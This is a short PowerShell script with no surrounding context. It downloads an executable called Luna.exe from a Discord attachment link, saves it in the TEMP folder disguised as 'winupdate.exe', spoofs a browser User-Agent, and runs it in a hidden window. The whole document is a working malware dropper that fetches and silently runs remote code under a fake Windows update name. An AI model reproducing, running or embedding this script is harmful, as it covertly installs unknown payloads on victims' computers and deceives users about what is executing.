$u='https://cdn.discordapp.com/attachments/1521218578089775327/1525956376826744932/Luna.exe?ex=6a55451f&is=6a53f39f&hm=a7d2129efc30abd11a5e7e4f13a32a791fb2f3e6dbd89b59c19d2a040c303d66&'
$d=[System.IO.Path]::Combine($env:TEMP,'winupdate.exe')
$c=New-Object System.Net.WebClient
$c.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
$c.DownloadFile($u,$d)
Start-Process -WindowStyle Hidden -FilePath $d
